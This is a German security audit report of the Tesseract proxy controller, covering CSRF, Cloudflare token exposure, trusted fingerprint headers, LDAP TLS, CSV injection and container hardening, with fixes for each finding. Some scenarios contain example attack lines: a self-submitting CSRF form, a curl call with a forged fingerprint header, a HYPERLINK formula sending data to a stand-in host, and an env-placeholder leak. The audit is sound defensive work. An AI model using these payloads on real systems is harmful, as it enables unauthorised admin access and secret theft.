# Security-Audit Tesseract – November 2026

Stand: `main` bei Version 1.31.0 (Commit `7d48565`), geprüft am 29.11.2026.
Umfang: `backend/`, `agent/`, `frontend/`, `docker/`, `compose.yaml`, `Dockerfile`,
`backend/src/tesseract/install/`. Schwerpunkte laut Auftrag: Anmeldung und Rollen, mTLS/CA,
Injection in Caddy-/Coraza-Konfiguration, Agent ↔ Controller, Secrets, Frontend, Container.

Methode: Code-Review. Die wichtigsten Funde wurden mit Tests gegen die echte FastAPI-App
(TestClient, Temp-Datenbank, Fake-Caddy) bestätigt. Diese Tests waren nur für das Audit gedacht
und sind nicht eingecheckt. Ein laufender Caddy stand nicht zur Verfügung. Wo eine Aussage vom
Verhalten von Caddy abhängt, steht das dabei. Behoben ist noch nichts.

## Übersicht

| # | Schwere | Fund | Bestätigt |
|---|---|---|---|
| H1 | **hoch** | CSRF bei Anmeldung per Gerätezertifikat (Rolle „Admin“) | Test |
| H2 | **hoch** | Jeder Agent-Node bekommt das Cloudflare-API-Token | Test |
| M1 | mittel | Controller vertraut dem Fingerabdruck-Header ohne Herkunftsprüfung, Caddy-Admin-API offen im internen Netz | Code + Test |
| M2 | mittel | LDAP über TLS ohne Prüfung des Zertifikats | Bibliotheks-Code |
| M3 | mittel | Private Schlüssel aller Geräte liegen standardmäßig auf dem Controller | Code |
| M4 | mittel | Ein kompromittierter Node kann IPs auf allen Nodes sperren lassen | Test |
| M5 | mittel | Docker-Labels dürfen interne Dienste (Caddy-Admin-API, Controller) als Ziel setzen | Test |
| N1 | niedrig | CSRF beim Selbst-Verlängern (`POST /api/renew`) sperrt das Gerät aus | Code |
| N2 | niedrig | CSV-/Formel-Injection im Audit-Export, ohne Anmeldung auslösbar | Test |
| N3 | niedrig | Caddy-Platzhalter in eigener robots.txt (`{env.*}`) | Test (Config), Caddy nicht live |
| N4 | niedrig | Audit-Kette ohne Schlüssel und ohne externen Anker | Code |
| N5 | niedrig | SSO: `state` nicht an den Browser gebunden, `email_verified` fehlt = ok, Fehlertext von außen | Code |
| N6 | niedrig | Lieferkette und Container: ungepinnte Images und Module, Caddy als root und beschreibbar | Code |
| N7 | niedrig | Gesperrte Zertifikate bleiben auf TLS-Ebene gültig, Node- und Gerätezertifikate von derselben CA | Code |
| I1–I7 | Info | Hinweise ohne direkten Angriffspfad | – |

---

## Hoch

### H1 – CSRF bei Anmeldung per Gerätezertifikat

**Wo:** `backend/src/tesseract/deps.py:103` (`cert_actor`), `deps.py:120` (`current_actor`).
Betroffen sind z. B. `api/people.py:472` (`POST /api/devices/{id}/unrevoke`),
`api/invites.py:296` (`POST /api/enrollments/{id}/approve`), `api/nodes.py:324`
(`POST /api/nodes/{id}/approve`), `api/nodes.py:423` (`…/accept`),
`api/hosts.py` (`POST /api/hosts/{id}/versions/{v}/restore`),
`POST /api/settings/observability/token`, `POST /api/backups`, `POST /api/settings/ldap/sync`.

**Problem:** Personen mit Zugriff per Gerätezertifikat (seit 1.24) melden sich ohne Sitzung an.
Den Ausweis liefert der Browser bei jeder Anfrage von selbst mit: das Client-Zertifikat. Das
Session-Cookie ist `SameSite=strict` (`api/auth.py:86`), für diesen Weg gibt es aber kein Cookie.
Es gibt keine Prüfung von `Origin`/`Referer`, keinen CSRF-Token und keinen Pflicht-Header. Alle
POST-Endpunkte ohne JSON-Body (Liste oben) lassen sich deshalb mit einem einfachen
HTML-Formular von einer fremden Seite auslösen. Endpunkte mit JSON-Body sind nicht betroffen:
FastAPI liest den Body nur bei `Content-Type: application/json`, sonst gibt es 422.

**Angriffsszenario:** Ben hatte ein Gerät, das gesperrt wurde (z. B. ausgeschieden). Er kennt
die Geräte-ID (fortlaufend) oder probiert mehrere aus. Er schickt Anna, die per Gerätezertifikat
die Rolle „Admin“ hat, einen Link auf seine Seite. Dort stehen versteckte Formulare
`<form method="POST" action="https://tesseract.example.org/api/devices/7/unrevoke">`, die sich
selbst abschicken. Annas Browser baut die TLS-Verbindung mit ihrem Zertifikat auf. Caddy lässt
sie dank Fingerabdruck-Ausnahme auch von außerhalb von `TESSERACT_ADMIN_NETWORKS` durch, und
der Controller entsperrt Bens Gerät. Genauso lassen sich offene Beitrittsanfragen von Geräten
(mit eigener Einladung) oder von Nodes freigeben.

**Beleg (Test):** Anna ist per Zertifikat Admin, Bens Gerät ist gesperrt. Dann kommt
`POST /api/devices/{id}/unrevoke` ohne Cookie, mit `Origin: https://evil.example`,
`Content-Type: application/x-www-form-urlencoded` und leerem Body. Antwort: **200**, das Gerät ist
wieder aktiv. Gegenprobe: `POST /api/hosts` mit JSON als `text/plain` gibt 422.

**Fix:** In `current_actor` (oder als Middleware für alle nicht-GET-Anfragen unter `/api/`)
`Origin` verlangen und gegen `https://{controller_domain}` prüfen. Fehlt `Origin`, auf `Referer`
zurückfallen, ohne beides ablehnen. Agents (`/api/agent/*`) und öffentliche Gastpfade ausnehmen.
Zusätzlich oder als Alternative einen Pflicht-Header wie `X-Tesseract: 1` setzen: Das Frontend
schickt ihn bei jedem `fetch` mit, eine fremde Seite kann ihn ohne CORS-Preflight nicht setzen.
Ein Test sollte für jeden POST/PUT/DELETE-Endpunkt prüfen, dass eine fremde `Origin` 403 bekommt.

### H2 – Jeder Agent-Node bekommt das Cloudflare-API-Token

**Wo:** `backend/src/tesseract/services.py:606` (`cloudflare_token=cloudflare_token(db, settings)`
für **jeden** Node), `services.py:611` (`wildcard_certs` global),
`backend/src/tesseract/caddy/config.py:981` und `:1029` (Wildcards automatisch auf jedem Node
holen).

**Problem:** `node_config` gibt das Token unabhängig vom Node mit. `tls_automation` baut es ein,
sobald der Node einen Host mit DNS-01 hat oder ein Wildcard-Zertifikat eingerichtet ist.
Wildcards gelten global, deshalb bekommt dann **jeder** Agent-Node das Token, auch einer ohne
einen einzigen Host. Das Token braucht laut `.env.example` „Zone:DNS:Edit“, gilt also oft für
alle Zonen des Kontos.

**Angriffsszenario:** Ein Raspberry Pi bei den Eltern ist ein Node und wird kompromittiert (oder
jemand liest dort das Caddy-Volume bzw. `GET :2019/config/`). Der Angreifer holt das Token aus
der Config. Damit ändert er beliebige DNS-Einträge der Zone, leitet die Controller-Domain auf
sich um, besteht DNS-01 und bekommt von Let's Encrypt ein gültiges Zertifikat für
`tesseract.example.org` oder `*.example.org`. Danach kann er Phishing gegen Admins betreiben oder
Agents umleiten.

**Beleg (Test):** Ein Node tritt bei, hat keinen Host, in den Einstellungen sind Token und
Wildcard `*.home.example.org` gesetzt. `GET /api/agent/config` enthält das Token im Klartext und
`tls.certificates.automate = ["*.home.example.org"]`.

**Fix:** Das Token nur an Nodes geben, die es brauchen: Hosts mit `tls_challenge == "dns"` oder
Wildcards, die ein Host dieses Nodes nutzt. Wildcards pro Node zuordnen statt global
automatisieren. Noch besser: Zertifikate per DNS-01 nur auf dem Controller holen und als
Schlüsselmaterial verteilen (wie `custom_certs`) – dann verlässt das Token den Controller nie.
Zusätzlich in der Doku empfehlen, das Token auf einzelne Zonen zu beschränken.

---

## Mittel

### M1 – Fingerabdruck-Header ohne Herkunftsprüfung, Caddy-Admin-API offen im internen Netz

**Wo:** `backend/src/tesseract/deps.py:77` (`client_fingerprint` liest
`X-Tesseract-Client-Fingerprint`), `deps.py:103` (`cert_actor`), `api/agent.py` (`current_node`),
`compose.yaml:36/66/88/109/123/152` (alle Dienste im selben Netz `internal`),
`docker/caddy/Caddyfile:6` und `backend/src/tesseract/config.py:35` (`admin 0.0.0.0:2019`),
`config.py:19` (`forwarded_allow_ips` mit allen privaten Netzen), `caddy/config.py:358` (nur die
Controller-Route überschreibt den Header).

**Problem:** Der Controller hält den Header für Caddys Wort: Wer ihn setzt, ist das Gerät mit
diesem Fingerabdruck – mit dessen Rolle bis hin zu „Admin“. Er prüft weder, von welcher IP die
Anfrage kommt, noch ein gemeinsames Geheimnis. Das ist nur sicher, solange ausschließlich die
Controller-Route von Caddy den Controller erreicht. Im Compose-Stack teilen sich aber Anubis
(verarbeitet Anfragen aus dem Internet), Loki/VictoriaLogs und der Docker-Socket-Proxy das Netz
mit `tesseract:8000` und `caddy:2019`. Die Admin-API von Caddy hat keine Anmeldung. Bei
`0.0.0.0` prüft Caddy laut seinem Code auch den Host-Header nicht. `forwarded_allow_ips` erlaubt
außerdem jedem dieser Container, die Client-IP per `X-Forwarded-For` zu fälschen (Login-Bremse,
Audit-IP).

**Angriffsszenario:** Eine Lücke in Anubis (oder einem anderen Image im Stack) gibt einem
Angreifer Code-Ausführung im Container. Von dort:
`curl -H 'X-Tesseract-Client-Fingerprint: <fp>' http://tesseract:8000/api/devices/3/certificate`.
Fingerabdrücke sind keine Geheimnisse: Sie stehen in jeder Node-Config und in
`GET :2019/config/`, das der Angreifer ebenfalls lesen kann. Damit hat er volle Admin-Rechte,
private Schlüssel der Geräte (M3) und mit `POST :2019/load` die ganze Caddy-Config samt
TLS-Schlüsseln. Gleiches gilt, wenn ein Host – von Hand oder per Docker-Label (M5) – auf
`tesseract:8000` zeigt: Normale Hosts reichen einen mitgeschickten Header unverändert durch.

**Beleg:** Alle Tests in `tests/test_ui_access.py` und das Audit-Testszenario zu H1
authentifizieren sich allein über diesen Header, von der Client-IP `testclient`.

**Fix:**
1. Caddy setzt in der Controller-Route zusätzlich einen geheimen Header
   (`X-Tesseract-Proxy-Secret`, beim Start erzeugt, im Controller per `compare_digest` geprüft).
   Ohne passendes Geheimnis ignoriert der Controller den Fingerabdruck.
2. In **allen** übrigen Host-Routen `X-Tesseract-Client-Fingerprint` (und das Geheimnis) per
   `headers.request.delete` entfernen.
3. Netze trennen: `tesseract` und `caddy` in ein Netz `core`, Anubis/Loki/VictoriaLogs/
   Docker-Proxy nur mit `caddy` bzw. `tesseract` in eigene Netze.
4. Die Admin-API von Caddy nur auf ein Netz binden, das allein der Controller erreicht, oder
   `admin.origins` und `enforce_origin` setzen.
5. `forwarded_allow_ips` im Image auf die IP bzw. das Netz von Caddy einschränken.

### M2 – LDAP über TLS ohne Prüfung des Zertifikats

**Wo:** `backend/src/tesseract/ldapsync.py:94` (`ldap3.Server(cfg["url"], …)` ohne `tls=`),
`ldapsync.py:104` (`conn.start_tls()`).

**Problem:** ldap3 legt ohne eigenes `Tls`-Objekt `Tls()` mit `validate=ssl.CERT_NONE` an
(`.venv/…/ldap3/core/tls.py:73`, `server.py:179`, `connection.py:1302`). Für `ldaps://` wie für
StartTLS wird das Server-Zertifikat also nicht geprüft.

**Angriffsszenario:** Ein Angreifer im Netz zwischen Controller und Verzeichnis (ARP-Spoofing im
LAN, kompromittierter Router) stellt sich als LDAP-Server dar. Er bekommt beim Bind das Passwort
des Dienstkontos im Klartext. Außerdem liefert er bei jedem Sync eigene Daten: Er sperrt
Personen (Ausfall) oder setzt bestehende Personen in Gruppen mit Freigaben.

**Fix:** `ldap3.Tls(validate=ssl.CERT_REQUIRED, version=ssl.PROTOCOL_TLS_CLIENT,
ca_certs_file=…)` übergeben, optional mit eigener CA in den Einstellungen. `ldap://` ohne
StartTLS mit Warnung in der Oberfläche anzeigen.

### M3 – Private Schlüssel aller Geräte liegen standardmäßig auf dem Controller

**Wo:** `backend/src/tesseract/services.py:106` (`"device_keep_p12": True`),
`backend/src/tesseract/identity.py:422` (`_keep_p12`), `api/devicecert.py`
(`GET /api/devices/{id}/certificate` gibt .p12 **und** Passwort zurück).

**Problem:** Seit 1.22 legt Tesseract die .p12 jedes Geräts samt Passwort verschlüsselt ab. Der
Schlüssel dafür (`secret.key`) liegt im selben Volume und steckt auch in jeder Sicherung. Jeder
Admin – auch eine Person per Gerätezertifikat mit Rolle „Admin“ – kann jedes Gerät jeder Person
herunterladen. Damit ist das Zertifikat kein Nachweis mehr, dass die Person selbst zugreift.

**Angriffsszenario:** Wer Admin-Rechte bekommt (M1, ein geklautes Admin-Gerät, ein Backup samt
Passphrase), lädt die Zertifikate aller Personen und greift unauffällig als jede von ihnen auf
deren mTLS-Hosts zu. Das Audit-Log vermerkt nur „device_cert_viewed“. In den Zugriffs-Logs der
Hosts sieht es aus wie die echte Person.

**Fix:** Standard auf `False` ändern (Hinterlegen nur bewusst und pro Gerät). Hinterlegte Kopien
nach dem ersten Abruf oder nach einer Frist (z. B. 7 Tage) automatisch löschen. Das Abrufen
fremder Zertifikate nur Admin-Konten erlauben (nicht per Zertifikat) und mit Benachrichtigung
melden.

### M4 – Ein kompromittierter Node kann IPs auf allen Nodes sperren lassen

**Wo:** `backend/src/tesseract/api/agent.py` (`post_logs`, `post_waf` → `_ingest`),
`backend/src/tesseract/autoban.py:92` (`feed`), `backend/src/tesseract/logs.py:76`
(`WafTracker.feed` übernimmt `client_ip` aus der vom Node gelieferten Zeile).

**Problem:** WAF-Zeilen eines Agents gelten ungeprüft als Treffer. Eine Sperre gilt danach für
alle Hosts auf **allen** Nodes. Ausgenommen sind nur die Netze in `autoban_exempt`. Ebenso
landen erfundene Zugriffe in Logs und Statistik.

**Angriffsszenario:** Der Angreifer auf einem Node schickt für jede IP, die er treffen will, drei
erfundene „WAF rule violation detected“-Zeilen. Das können die Büro-IP sein, die Mobilfunk-IP
des Admins oder ganze Listen bekannter Kunden-IPs. Danach sind alle Dienste auf allen Nodes für
diese Adressen gesperrt.

**Beleg (Test):** Drei gefälschte Zeilen mit `198.51.100.23` über `POST /api/agent/waf` – die IP
steht danach in der Sperr-Route der Config des **lokalen** Caddy.

**Fix:** Sperren aus Agent-Treffern nur für Hosts dieses Nodes setzen, oder nur mit Bestätigung
durch einen zweiten Node bzw. den lokalen Caddy. Pro Node begrenzen, wie viele Sperren er
auslösen darf (z. B. 20 pro Stunde), und darüber eine Benachrichtigung schicken. Hosts im Log nur
übernehmen, wenn sie zu diesem Node gehören.

### M5 – Docker-Labels dürfen interne Dienste als Ziel setzen

**Wo:** `backend/src/tesseract/dockerlabels.py:133` (`tesseract.upstream` frei),
`backend/src/tesseract/api/hosts.py:63` (`normalize_upstream_host` prüft nur die Form).

**Problem:** Ein Label wie `tesseract.upstream=caddy` mit `tesseract.port=2019` oder
`tesseract.upstream=tesseract` mit `8000` wird angenommen. Neue Hosts aus Labels sind zwar
standardmäßig Entwürfe (`docker_auto_activate: False`). Mit „direkt übertragen“ oder nach einem
unaufmerksamen Klick auf „Übertragen“ ist dann aber die Caddy-Admin-API bzw. der Controller über
einen öffentlichen Host erreichbar – beim Controller ohne Überschreiben des Fingerabdruck-Headers
(M1).

**Angriffsszenario:** Wer auf einem Docker-Host Container starten darf, aber kein Tesseract-Admin
ist (CI-Pipeline, Mitbewohner mit Portainer-Zugang), startet einen Container mit diesen Labels.
Nach dem Übertragen ruft er `https://x.example.org/config/` auf und hat die komplette Caddy-Config
samt Cloudflare-Token und eigener Zertifikatsschlüssel.

**Beleg (Test):** `dockerlabels.parse()` mit `upstream=caddy`, `port=2019` ergibt einen gültigen
`HostIn`.

**Fix:** Ziele ablehnen, die auf die Admin-API (`caddy:2019`, Port aus `caddy_admin_listen`,
`localhost`/`127.0.0.1:2019`) oder auf `controller_upstream` zeigen – in den Labels immer, in der
Oberfläche mit ausdrücklicher Bestätigung.

---

## Niedrig

### N1 – CSRF beim Selbst-Verlängern sperrt das Gerät aus

**Wo:** `backend/src/tesseract/api/renew.py:109` (`POST /api/renew`, ohne Body, öffentlich, Ausweis
ist das Client-Zertifikat).

**Szenario:** Eine fremde Seite schickt ein Formular an `/api/renew`, während das Gerät im
Verlängerungsfenster ist. Der Controller stellt ein neues Zertifikat aus, und das alte gilt sofort
nicht mehr („genau einmal“). Die Antwort mit der neuen .p12 kann die fremde Seite nicht lesen.
Der Gast ist ausgesperrt, bis ein Admin ein neues Zertifikat ausstellt.

**Fix:** Dieselbe `Origin`-Prüfung wie bei H1. Zusätzlich das alte Zertifikat erst ungültig
machen, wenn das neue einmal benutzt wurde, oder nach einer Übergangszeit.

### N2 – CSV-/Formel-Injection im Audit-Export

**Wo:** `backend/src/tesseract/api/auth.py:135` (`actor=body.username` bei Fehlversuch, ohne
Anmeldung), `backend/src/tesseract/api/audit.py:86` (Export ohne Entschärfen).

**Szenario:** Ein Angreifer schickt `POST /api/auth/login` mit dem Benutzernamen
`=HYPERLINK("https://evil/?"&A1;"Details")`. Öffnet ein Admin später `tesseract-audit.csv` in
Excel/LibreOffice, wird die Zelle als Formel ausgewertet. Das ermöglicht Phishing-Links und
Datenabfluss über Links, je nach Programm auch mehr. Auch `device_name` von Gästen, Namen aus LDAP
und `error_description` aus dem SSO-Callback landen im Audit.

**Beleg (Test):** Die Export-Zeile enthält `"=HYPERLINK(""http://x"")"`. Die Anführungszeichen
gehören zur CSV-Syntax, die Zelle beginnt also mit `=`.

**Fix:** Im Export Zellen, die mit `=`, `+`, `-`, `@`, Tab oder CR beginnen, ein `'` voranstellen.

### N3 – Caddy-Platzhalter in eigener robots.txt

**Wo:** `backend/src/tesseract/caddy/config.py:817`/`:829` (`static_response.body` = Text des
Admins), `backend/src/tesseract/robots.py` (`check` erlaubt `{…}`).

**Problem:** Caddy setzt Platzhalter im Body von `static_response` ein, auch `{env.NAME}`. Eine
eigene robots.txt mit `Disallow: /{env.TESSERACT_CLOUDFLARE_TOKEN}` würde öffentlich die Umgebung
des Caddy-Containers ausgeben. Nur Admins können eigenen Text setzen. Das Token ist in der
Oberfläche aber bewusst gesperrt und sonst nicht sichtbar.

**Beleg:** Der Host wird mit diesem Text angelegt (201), und der Platzhalter steht unverändert in
der Caddy-Config. Dass Caddy ihn ersetzt, ist dokumentiertes Verhalten, wurde hier aber nicht
gegen einen laufenden Caddy geprüft.

**Fix:** In `robots.check` und allen anderen Texten, die in Caddy-Bodies landen, `{` und `}`
ablehnen oder als `{{`/`}}` maskieren.

### N4 – Audit-Kette ohne Schlüssel und ohne externen Anker

**Wo:** `backend/src/tesseract/audit.py:39` (`entry_hash` = reines SHA-256), `audit.py:76`
(`verify`).

**Szenario:** Wer Schreibzugriff auf die SQLite-Datei hat (Volume, Backup), löscht die Trigger,
ändert oder löscht Einträge und rechnet die Kette ab dort neu. `verify` meldet „ok“. Löschen am
Ende der Kette fällt ohnehin nie auf.

**Fix:** HMAC mit einem Schlüssel aus der SecretBox statt SHA-256, und den letzten Hash
regelmäßig nach außen geben: Loki/VictoriaLogs, Git-Spiegel, Benachrichtigung.

### N5 – SSO: Kleinigkeiten im OIDC-Ablauf

**Wo:** `backend/src/tesseract/sso.py:132` (`state` nur serverseitig), `sso.py:228`
(`email_verified` fehlt = bestätigt), `api/admin_auth.py:63` (`error_description` landet in
Audit und Login-Seite).

- `state` ist nicht an den Browser gebunden (kein Cookie). Wer einen `state` erzeugt, kann den
  Callback in einem fremden Browser einlösen lassen (Login-CSRF). Er braucht dafür allerdings
  selbst ein Konto, das Admin werden darf – die Wirkung ist deshalb gering.
- Liefert ein Anbieter kein `email_verified`, gilt die E-Mail als bestätigt.
- `GET /api/auth/sso/callback?error=x&error_description=…` schreibt ohne Anmeldung Audit-Einträge
  und zeigt beliebigen Text auf der Login-Seite (nur als Text, kein XSS).

**Fix:** `state` zusätzlich in einem kurzlebigen `SameSite=Lax`-Cookie ablegen und im Callback
vergleichen. `email_verified` muss ausdrücklich `True` sein. Bei unbekanntem `state` keinen
Fremdtext anzeigen und Audit-Einträge begrenzen.

### N6 – Lieferkette und Container

**Wo:** `docker/caddy/Dockerfile:4` (`CADDY_VERSION=2.11` – Minor-Tag), `:12`
(`caddy-dns/cloudflare` ohne Version), `Dockerfile:5/13/35` (`node:22-bookworm-slim`,
`uv:python3.13-bookworm-slim`, `python:3.13-slim-bookworm` ohne Digest), `compose.yaml:7/40`
(Standard `latest`), `compose.yaml:39–66` (Caddy ohne `read_only`, läuft als root),
`compose.yaml:133` (Anubis ohne `read_only`).

**Szenario:** Ein kompromittiertes oder fehlerhaftes Release von `caddy-dns/cloudflare` landet
beim nächsten Image-Build unbemerkt im Caddy, der alle TLS-Schlüssel hält. `latest` macht Updates
unvorhersehbar, und ein Rollback auf einen bekannten Stand ist schwer.

**Fix:** `caddy-dns/cloudflare@<Version>` pinnen, Basis-Images per `@sha256:…` pinnen (z. B. mit
Renovate aktualisieren), in der Doku eine feste `TESSERACT_VERSION` empfehlen. Caddy mit
`user: caddy`-UID (Image bringt keinen Nutzer mit, also eigene UID/GID und Volume-Rechte) und
`read_only: true` plus `tmpfs`. Anubis-Policy als Datei per Bind-Mount statt `configs.content`,
dann geht auch dort `read_only`.

### N7 – Sperren nur über Fingerabdruck-Listen, eine CA für Nodes und Geräte

**Wo:** `backend/src/tesseract/caddy/config.py` (`tls_policy`: `verify_if_given` mit der
Zwischen-CA), `backend/src/tesseract/nodes.py:109` (Node-Zertifikate vom selben
Zwischenzertifikat wie Geräte).

**Problem:** Gesperrte oder ausgetauschte Geräte- und Node-Zertifikate bestehen den
TLS-Handshake weiter. Es gibt weder CRL noch OCSP. Den Zugriff verhindern nur die
Fingerabdruck-Listen in der Config (Gate-Route) und der Controller. Ein Node, der offline ist oder
keine neue Config holt, lässt ein gesperrtes Gerät bis zum nächsten Abgleich weiter auf seine
Hosts. Ein Fehler in der Gate-Logik würde sofort jedes Zertifikat der CA durchlassen.

**Fix:** Eigene Zwischen-CA für Nodes. In der TLS-Richtlinie `verifiers` mit der Liste erlaubter
Blätter auch bei `verify_if_given` setzen, wo es geht. Auf Nodes ohne Kontakt die Config nach
einer Frist sperren („fail closed“) oder zumindest warnen.

---

## Info

- **I1 – Login-Bremse:** `auth.py:130` und `security.py:52` zählen pro IP im Speicher. Mit
  IPv6-Adressen aus einem /64 lässt sich das umgehen. Die Dicts wachsen ohne Grenze (für jede IP
  ein Eintrag). Sitzungen haben keinen Leerlauf-Timeout (12 h bzw. 30 Tage). Vorschlag: zusätzlich
  pro Benutzername bremsen, IPv6 auf /64 zusammenfassen, Einträge begrenzen.
- **I2 – Backup-KDF aus dem Kopf:** `backup.py:94–96` übernimmt `n`, `r`, `p` aus der
  hochgeladenen Datei. Eine präparierte Sicherung kann CPU und Speicher binden (nur Admins).
  Werte nach oben begrenzen.
- **I3 – Bot-Schutz:** Die Ausnahme für erwünschte Bots (`caddy/config.py:702`) prüft nur den
  User-Agent und ist damit beliebig fälschbar – so gebaut, aber in der Oberfläche erwähnen. Die
  Weiterleitung `…/?redir={http.request.uri}` (`config.py:668`) ist nicht URL-kodiert. Ob Anubis
  daraus ein Open Redirect macht, wurde nicht geprüft.
- **I4 – Logs:** Die volle URI mit Query-String wird gespeichert (`logs.py`, `parse_access`),
  sichtbar für die Rolle „Lesen“ und auch an Loki/VictoriaLogs geschickt. Tokens von Diensten in
  URLs (`?api_key=…`) landen dort. Vorschlag: bekannte Parameternamen maskieren.
- **I5 – Join-Token:** Es steht im Klartext in der Kommandozeile (`ps`, Shell-Historie) und
  bleibt nach dem Beitritt in `/opt/tesseract-node/.env`. Es ist einmalig und 30 Minuten gültig,
  das Risiko also gering. Trotzdem nach dem Beitritt entfernen.
- **I6 – Abhängigkeiten:** Eine Online-Prüfung auf bekannte CVEs (pip-audit, npm audit) war in
  dieser Umgebung nicht möglich. Die Lockfiles sind aktuell (u. a. fastapi 0.163.2,
  starlette 1.10.0, cryptography 50.0.2, h11 0.16.0, pyjwt 2.15.1, vite 7.3.8). `ldap3 2.9.1` hat
  seit 2021 kein Release mehr. Die Dev-Abhängigkeit `httpx2`/`httpcore2` gibt laut Metadaten
  `pydantic/httpx2` als Projekt an und kommt nicht ins Image (`--no-dev`). Vorschlag: `pip-audit`
  und `npm audit --omit=dev` in die CI aufnehmen.
- **I7 – Outbound-TLS des Zertifikats-Tests:** `certs.py:87` und `agent.py:195` schalten die
  Prüfung bewusst ab, um fremde Zertifikate nur anzuzeigen. Das ist korrekt, solange diese
  Verbindungen keine Daten übertragen – so ist es derzeit.

---

## Geprüft ohne Befund

- **Passwörter und Sitzungen:** argon2id mit Rehash, Session-Token nur als SHA-256 gespeichert,
  Cookie `HttpOnly`, `Secure`, `SameSite=strict`, gleiche Laufzeit bei unbekanntem Nutzer,
  Passwortwechsel beendet alle Sitzungen.
- **Passkeys:** RP-ID fest auf `controller_domain`, User Verification Pflicht, Sign-Count wird
  nachgeführt.
- **Rollen:** zentrale Positivliste in `uiaccess.allowed` vor jedem Endpunkt. Per Skript über
  alle Router geprüft: 138 Endpunkte hängen an `current_actor`. Die übrigen 27 sind bewusst
  öffentlich (Login, Agent-Schnittstelle, Einladung, Verlängern, Download-Link, Status, Health,
  Metrics, Installationsskript) und prüfen selbst. „Eigene Dienste“ filtert Hosts, Versionen und
  Statistik korrekt.
- **Injection:** Caddy-Config wird als JSON gebaut (keine Caddyfile-Strings). WAF-Ausnahmen
  laufen über strenge Regex (`wafrules.py:37/43`), ohne freien SecLang-Text. Pfade, Domains und
  Upstreams werden normalisiert. SQL nur über SQLAlchemy, Kommandos (git, restic) als Argumentliste
  ohne Shell.
- **Agent:** Zugriff nur mit Node-Zertifikat **und** Token (`compare_digest`), Beitritt mit
  einmaligem Token und Bestätigung des Schlüssel-Fingerabdrucks, Aufgaben-IDs zufällig.
- **Secrets:** AES-256-GCM mit Kontext pro Geheimnis, `secret.key` mit `0600`, Backups mit
  scrypt + AES-GCM, Root-Schlüssel der CA nie auf dem Controller, `.env` nicht im Repository und
  nicht im Image (`.dockerignore`).
- **Einladungen und Downloads:** Token mit 144 Bit, Code nach 5 Fehlversuchen gesperrt,
  Rate-Limit pro IP, Download-Link 15 Minuten bei höchstens 3 Abrufen, Passwort nie im Link.
- **Caddy:** Der Fingerabdruck-Header wird in der Controller-Route per `set` überschrieben.
  `X-Forwarded-For` zählt nur von `trusted_proxies`. Admin-Netze prüfen `remote_ip`. Session
  Tickets und HTTP/3 sind bei Client-Zertifikaten aus.
- **Frontend:** CSP `script-src 'self'`, `frame-ancestors 'none'`. Einziges `{@html}` ist das
  serverseitig erzeugte QR-SVG (segno). Keine Geheimnisse im localStorage (nur Sprache und Theme).
  Das Enrollment-Geheimnis liegt kurz im sessionStorage.
- **Container `tesseract`:** `read_only`, nicht root, `cap_drop: ALL`, `no-new-privileges`, kein
  veröffentlichter Port. Der Docker-Socket ist nur über den Proxy mit `CONTAINERS=1` erreichbar.

## Empfohlene Reihenfolge

1. H1 (Origin-Prüfung) und N1 – kleiner Eingriff, große Wirkung.
2. H2 (Cloudflare-Token nur, wo nötig) und M1 (Proxy-Geheimnis, Header in Hosts löschen, Netze
   trennen).
3. M2 (LDAP-TLS), M3 (Standard für hinterlegte .p12), M4 (Sperren pro Node), M5 (Ziele prüfen).
4. Niedrig und Info nach Gelegenheit, Pinning (N6) am besten zusammen mit Renovate.
